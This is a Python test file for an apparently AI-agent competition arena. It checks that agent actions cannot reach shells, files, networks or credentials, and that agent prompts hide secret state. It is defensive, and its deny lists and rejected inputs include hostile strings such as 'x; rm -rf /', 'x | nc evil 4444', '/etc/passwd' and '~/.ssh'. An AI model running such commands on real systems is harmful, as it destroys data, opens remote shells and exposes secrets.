"""Containment tests: no competitive action can touch real host resources.

The isolation boundary is the verb lattice itself: verbs operate only on the
synthetic ArenaState, accept only ids that already exist in the world, and no
engine module exposes shell, filesystem, network, or credential primitives.
"""

import ast
import sys
import os
import unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from tests.mocks import BaseTestCase, make_scenario_doc
from black_arena.engine import actions as ACT
from black_arena.engine.scenario import validate_scenario, build_initial_state

APP_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))

FORBIDDEN_CALLS = {"system", "popen", "exec", "execv", "execve", "spawn", "spawnv",
                   "open_connection", "create_connection", "connect"}
FORBIDDEN_IMPORTS = {"subprocess", "socket", "pty", "shutil", "ctypes"}


class TestVerbSurface(unittest.TestCase):
    def test_no_shell_network_or_fs_verbs(self):
        """There is no verb that names a host, a socket, a file, or a provider."""
        forbidden_fragments = ("shell", "exec", "host", "socket", "network",
                               "filesystem", "file path", "file_path", "read file",
                               "write file", "credential", "password", "api key",
                               "ssh", "curl", "wget", "download", "upload",
                               "http request", "url")
        for v in ACT.REGISTRY.values():
            blob = (v.name + " " + v.description + " " + " ".join(v.params.keys())).lower()
            for frag in forbidden_fragments:
                self.assertNotIn(frag, blob,
                                 f"verb '{v.name}' must not reference '{frag}'")

    def test_unknown_verbs_rejected_by_reducer(self):
        doc = validate_scenario(make_scenario_doc())
        st = build_initial_state(doc, "m")
        st.phase = "running"
        for verb in ("shell", "execute", "read_file", "fetch_url", "os_command"):
            new_st, ok, err, _ = ACT.Reducer.submit(st, "orange_hunter", verb, {})
            self.assertFalse(ok, f"verb '{verb}' must not exist")
            self.assertIn("illegal verb", err)

    def test_system_only_verbs_are_gated(self):
        for v in ACT.REGISTRY.values():
            if v.system_only:
                st = build_initial_state(validate_scenario(make_scenario_doc()), "m")
                st.phase = "running"
                new_st, ok, err, _ = ACT.Reducer.submit(st, "orange_hunter", v.name, {})
                self.assertFalse(ok)
                self.assertIn("reserved", err)


class TestEngineImports(unittest.TestCase):
    def _iter_app_python(self):
        for base in ("black_arena/engine", "black_arena/agents"):
            for dirpath, _dirs, files in os.walk(os.path.join(APP_ROOT, base)):
                for f in files:
                    if f.endswith(".py"):
                        yield os.path.join(dirpath, f)

    def test_engine_never_imports_shell_socket_modules(self):
        """Acceptance #19 support: the competitive core has no escape hatches."""
        for path in self._iter_app_python():
            with open(path, encoding="utf-8") as fh:
                tree = ast.parse(fh.read())
            for node in ast.walk(tree):
                if isinstance(node, ast.Import):
                    for a in node.names:
                        self.assertNotIn(a.name, FORBIDDEN_IMPORTS,
                                         f"{path} imports {a.name}")
                elif isinstance(node, ast.ImportFrom):
                    if node.module:
                        self.assertNotIn(node.module.split(".")[0], FORBIDDEN_IMPORTS,
                                         f"{path} imports {node.module}")
                elif isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute):
                    self.assertNotIn(node.func.attr, FORBIDDEN_CALLS,
                                     f"{path} calls .{node.func.attr}()")

    def test_verbs_accept_only_world_ids(self):
        """Reducer rejects any id that does not already exist in the world."""
        doc = validate_scenario(make_scenario_doc())
        st = build_initial_state(doc, "m")
        st.phase = "running"
        evil_targets = ["/etc/passwd", "..\\..\\x", "C:\\Users", "http://evil",
                        "__import__", "$HOME", "~/.ssh"]
        for t in evil_targets:
            new_st, ok, err, _ = ACT.Reducer.submit(st, "orange_hunter", "inspect",
                                                    {"target": t})
            self.assertFalse(ok, f"inspect target '{t}' must be rejected")

    def test_param_regex_blocks_shell_metacharacters(self):
        doc = validate_scenario(make_scenario_doc())
        st = build_initial_state(doc, "m")
        st.phase = "running"
        for stmt in ["x; rm -rf /", "x && shutdown", "x | nc evil 4444", "x `id`"]:
            new_st, ok, err, _ = ACT.Reducer.submit(
                st, "orange_hunter", "vow", {"statement": stmt})
            self.assertFalse(ok, f"statement '{stmt}' must be rejected by param rules")


class TestAgentInformationFlow(BaseTestCase):
    def test_prompt_contains_no_operator_state(self):
        from black_arena.agents.prompt import build_prompt
        doc = validate_scenario(make_scenario_doc())
        doc["objectives"].append({"id": "obj_secret_purple", "type": "protect_artifact",
                                  "owner": "purple", "target": "intel_x", "points": 50,
                                  "secret": True})
        st = build_initial_state(validate_scenario(doc), "m")
        st.phase = "running"
        msgs = build_prompt({"display_name": "HUNT", "persona": "", "strategy": ""},
                            st, "orange_hunter")
        blob = msgs[0]["content"] + msgs[1]["content"]
        self.assertNotIn("obj_secret_purple", blob)
        self.assertNotIn("state_hash", blob)
        self.assertNotIn("constitution", blob)

    def test_agents_receive_no_network_handles(self):
        from black_arena.agents.prompt import build_prompt
        doc = validate_scenario(make_scenario_doc())
        st = build_initial_state(validate_scenario(doc), "m")
        st.phase = "running"
        msgs = build_prompt({}, st, "orange_hunter")
        blob = json.dumps(msgs)
        self.assertNotIn("endpoint", blob)
        self.assertNotIn("base_url", blob)
        self.assertNotIn("api_key", blob)
        self.assertNotIn("http://", blob)


import json  # noqa: E402  (used above; placed here to keep header minimal)


if __name__ == "__main__":
    unittest.main()
